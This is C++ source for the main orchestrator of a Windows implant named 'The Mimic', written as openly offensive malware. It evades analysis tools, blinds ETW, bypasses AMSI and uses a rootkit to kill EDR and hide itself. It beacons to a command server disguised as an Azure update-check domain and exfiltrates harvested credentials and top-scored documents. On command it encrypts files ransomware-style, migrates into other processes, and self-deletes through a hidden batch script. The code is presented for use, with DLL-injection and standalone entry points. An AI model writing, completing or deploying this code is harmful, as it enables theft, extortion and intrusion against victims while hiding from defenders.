/*
 * The Mimic — Main Orchestrator (C++ native)
 * Entry point. Phase management. Thread coordination.
 * Supports standalone exe and DLL injection (DllMain).
 */

#include "mimic.h"
#include "mimic_syscalls_v2.h"  // Indirect syscalls + ETW blind + HW BP AMSI + sleep obfuscation

// ============================================================
// ANTI-FORENSICS
// ============================================================

static const char* ANALYSIS_TOOLS[] = {
    "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe",
    "wireshark.exe", "fiddler.exe", "x64dbg.exe", "x32dbg.exe",
    "ida.exe", "ida64.exe", "ghidra.exe", "autoruns.exe",
    "autoruns64.exe", "tcpview.exe", "sysmon.exe", "sysmon64.exe",
    nullptr
};

static bool ScanForAnalysts() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32W pe = { sizeof(pe) };
    bool found = false;
    if (Process32FirstW(snap, &pe)) {
        do {
            std::wstring wname(pe.szExeFile);
            std::string name(wname.begin(), wname.end());
            for (auto& c : name) c = (char)tolower(c);

            for (int i = 0; ANALYSIS_TOOLS[i]; i++) {
                if (name == ANALYSIS_TOOLS[i]) {
                    found = true;
                    break;
                }
            }
            if (found) break;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return found;
}

// ============================================================
// MAIN ORCHESTRATOR
// ============================================================

class Mimic {
public:
    void Run(const std::string& domain, double learnHours = 0) {
        m_running = true;

        // Init indirect syscalls (2026 — bypasses ETW + InstrumentationCallback)
        if (!Syscall::Init()) return;

        // Blind ETW telemetry before doing anything else
        Syscall::BlindETW();

        // Patchless AMSI bypass via hardware breakpoints
        Syscall::PatchlessAMSIBypass();

        // Init stack spoofing for clean call stacks
        Syscall::InitStackSpoof();

        // Init C2
        C2::Init(domain.empty() ? ENC("update-check.azurewebsites.net") : domain);

        // Load existing profile
        Profiler::Load(&m_profile);
        if (m_profile.start_time == 0)
            m_profile.start_time = (double)time(NULL);

        if (learnHours > 0)
            Config::LEARN_HOURS = learnHours;

        m_phase = Phase::Learn;
        LearningPhase();
    }

    void Stop() {
        m_running = false;
        Profiler::Stop();
        Brain::StopMonitors();
        Parasite::Cleanup();
        Rootkit::Cleanup();
    }

private:
    std::atomic<bool> m_running{false};
    Phase m_phase = Phase::Learn;
    BehaviorProfile m_profile = {};

    void LearningPhase() {
        Profiler::Start(&m_profile);

        while (m_running && !Profiler::IsModelReady(&m_profile)) {
            if (ScanForAnalysts()) {
                m_phase = Phase::Dormant;
                Profiler::Stop();
                Sleep(3600000);  // 1 hour
                m_phase = Phase::Learn;
                Profiler::Start(&m_profile);
                continue;
            }
            Sleep(60000);
        }

        m_phase = Phase::Active;
        ActivePhase();
    }

    void ActivePhase() {
        C2::SetProfile(&m_profile);

        // Try loading rootkit for stealth
        bool hasRootkit = Rootkit::LoadDriver();
        if (hasRootkit) {
            // Kill EDR processes + strip kernel callbacks
            Rootkit::NeutralizeEDR();
            // Hide our own process
            Rootkit::HideProcess(GetCurrentProcessId());
        }

        // Launch subsystems
        std::vector<std::thread> threads;

        // Brain: assess + harvest
        threads.emplace_back([this]{ BrainThread(); });

        // Parasite: follow foreground
        threads.emplace_back([this]{ ParasiteThread(); });

        // C2: beacon loop
        threads.emplace_back([this]{ C2Thread(); });

        // Anti-forensics
        threads.emplace_back([this]{ AFThread(); });

        // Clipboard + screen monitors
        Brain::StartClipboardMonitor();
        Brain::StartScreenCapture(&m_profile);

        // Health monitor
        while (m_running) {
            // Restart dead threads could go here
            // For now just keep profiling
            Sleep(30000);
            Profiler::Save(&m_profile);
        }

        for (auto& t : threads)
            if (t.joinable()) t.join();
    }

    void BrainThread() {
        // Assess target
        Assessment a = Brain::Assess();

        // Harvest credentials
        auto creds = Brain::HarvestCredentials();
        for (auto& c : creds) {
            std::string json = "{\"type\":\"" + c.type + "\",\"source\":\"" +
                               c.source + "\",\"key\":\"" + c.key + "\"}";
            std::vector<uint8_t> data;
            if (!c.raw_data.empty()) {
                // Send metadata + raw
                data.assign(json.begin(), json.end());
                data.push_back(0);
                data.insert(data.end(), c.raw_data.begin(), c.raw_data.end());
            } else if (!c.value.empty()) {
                json = "{\"type\":\"" + c.type + "\",\"source\":\"" + c.source +
                       "\",\"key\":\"" + c.key + "\",\"value\":\"" + c.value + "\"}";
                data.assign(json.begin(), json.end());
            }
            if (!data.empty()) C2::QueueExfil(data, 0);
        }

        // Score and exfil documents
        auto docs = Brain::ScoreDocuments();
        int exfil_count = std::min((int)docs.size(), 20);
        for (int i = 0; i < exfil_count; i++) {
            HANDLE hf = CreateFileA(docs[i].second.c_str(), GENERIC_READ,
                                     FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
            if (hf == INVALID_HANDLE_VALUE) continue;
            DWORD sz = GetFileSize(hf, NULL);
            if (sz > 256 * 1024) sz = 256 * 1024;  // 256KB cap
            std::vector<uint8_t> buf(sz);
            DWORD br;
            ReadFile(hf, buf.data(), sz, &br, NULL);
            CloseHandle(hf);
            buf.resize(br);

            std::string meta = "{\"path\":\"" + docs[i].second +
                               "\",\"score\":" + std::to_string(docs[i].first) + "}";
            std::vector<uint8_t> packet(meta.begin(), meta.end());
            packet.push_back(0);
            packet.insert(packet.end(), buf.begin(), buf.end());
            C2::QueueExfil(packet, 1);
        }

        // Continuous: periodically re-harvest
        while (m_running) {
            Sleep(300000);  // 5 min
            C2::FlushExfil();
        }
    }

    void ParasiteThread() {
        while (m_running) {
            if (Profiler::IsNormalWindow(&m_profile)) {
                auto fg = Profiler::GetForeground();
                if (fg.pid && !fg.exe_path.empty() &&
                    !Config::IsProtected(fg.exe_path) &&
                    fg.pid != Parasite::CurrentHost()) {
                    Parasite::Migrate(fg.pid);
                }
            }
            Sleep(Config::MIGRATION_CHECK_MS);
        }
    }

    void C2Thread() {
        while (m_running) {
            if (Profiler::IsNormalWindow(&m_profile)) {
                auto tasking = C2::Beacon();
                if (!tasking.empty()) {
                    // Check for self-destruct
                    if (tasking[0] == 0x10) {
                        SelfDestruct();
                        return;
                    }

                    auto result = C2::ExecuteTasking(tasking);
                    if (!result.empty()) {
                        // Handle special responses
                        std::string r(result.begin(), result.end());

                        if (r.substr(0, 7) == "LOCKER:") {
                            std::vector<uint8_t> passphrase(result.begin() + 7, result.end());
                            if (Brain::ActivateLocker(passphrase)) {
                                auto docs = Brain::ScoreDocuments();
                                int count = Brain::LockFiles(docs);
                                std::string msg = "LOCKED:" + std::to_string(count);
                                C2::QueueExfil(std::vector<uint8_t>(msg.begin(), msg.end()));
                            } else {
                                C2::QueueExfil({'L','O','C','K','E','R',':','b','a','d'});
                            }
                        }
                        else if (r.substr(0, 8) == "MIGRATE:") {
                            DWORD pid = (DWORD)atoi(r.c_str() + 8);
                            Parasite::Migrate(pid);
                        }
                        else {
                            C2::QueueExfil(result);
                        }
                    }
                }
                C2::FlushExfil();
            }

            // Traffic-shaped delay with sleep obfuscation
            // .text section encrypted during sleep — invisible to memory scanners
            double delay = C2::GetBeaconDelay(&m_profile);
            DWORD wait_ms = (DWORD)(delay * 1000);
            // Sleep in obfuscated chunks (encrypt .text during each chunk)
            DWORD elapsed = 0;
            while (m_running && elapsed < wait_ms) {
                DWORD chunk = std::min((DWORD)5000, wait_ms - elapsed);
                Syscall::ObfuscatedSleep(chunk);
                elapsed += chunk;
            }
        }
    }

    void AFThread() {
        while (m_running) {
            if (ScanForAnalysts()) {
                Ghost::PlantDecoyConnections();
                Ghost::PlantPrefetchNoise();
                Sleep(300000);  // Quiet for 5 min
            }
            Sleep(30000);
        }
    }

    void SelfDestruct() {
        m_running = false;
        Brain::StopMonitors();
        Parasite::Cleanup();

        // Clear ADS stores
        std::string host = Ghost::FindADSHost();
        Ghost::DeleteADS(host, Config::STREAM_STATE);
        Ghost::DeleteADS(host, Config::STREAM_KEYS);
        Ghost::DeleteADS(host, Config::STREAM_EXFIL);
        Ghost::DeleteADS(host, Config::STREAM_BACKUP);

        Rootkit::Cleanup();

        // Self-delete own binary via cmd delayed execution
        char self_path[MAX_PATH];
        GetModuleFileNameA(NULL, self_path, MAX_PATH);
        char temp[MAX_PATH];
        GetTempPathA(MAX_PATH, temp);
        std::string bat = std::string(temp) + "cleanup.bat";

        HANDLE hf = CreateFileA(bat.c_str(), GENERIC_WRITE, 0, NULL,
                                 CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hf != INVALID_HANDLE_VALUE) {
            std::string script =
                "@echo off\r\n"
                "ping 127.0.0.1 -n 3 >nul\r\n"
                "del /f /q \"" + std::string(self_path) + "\"\r\n"
                "del /f /q \"" + bat + "\"\r\n";
            DWORD bw;
            WriteFile(hf, script.c_str(), (DWORD)script.size(), &bw, NULL);
            CloseHandle(hf);

            STARTUPINFOA si = { sizeof(si) };
            si.dwFlags = STARTF_USESHOWWINDOW;
            si.wShowWindow = SW_HIDE;
            PROCESS_INFORMATION pi = {};
            std::string cmd = "cmd.exe /c \"" + bat + "\"";
            CreateProcessA(NULL, (LPSTR)cmd.c_str(), NULL, NULL, FALSE,
                           CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
};

// ============================================================
// ENTRY POINTS
// ============================================================

static Mimic g_mimic;

// DLL entry (for reflective injection)
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        // Run in background thread so DllMain returns quickly
        std::thread([]{ g_mimic.Run("", 0); }).detach();
    }
    else if (reason == DLL_PROCESS_DETACH) {
        g_mimic.Stop();
    }
    return TRUE;
}

// Standalone entry
int main(int argc, char** argv) {
    std::string domain;
    double learn_hours = 0;
    bool demo = false;

    for (int i = 1; i < argc; i++) {
        std::string arg = argv[i];
        if (arg == "--domain" && i + 1 < argc) domain = argv[++i];
        else if (arg == "--learn-hours" && i + 1 < argc) learn_hours = atof(argv[++i]);
        else if (arg == "--demo") { demo = true; learn_hours = 0.001; }
    }

    if (demo) {
        // Visible output for testing
        printf("[MIMIC] C++ native build — demo mode\n");
        printf("  Phase: LEARN -> ACTIVE (fast)\n");
        printf("  Press Ctrl+C to stop\n\n");
    }

    // Ctrl+C handler
    SetConsoleCtrlHandler([](DWORD type) -> BOOL {
        if (type == CTRL_C_EVENT) {
            g_mimic.Stop();
            return TRUE;
        }
        return FALSE;
    }, TRUE);

    g_mimic.Run(domain, learn_hours);
    return 0;
}
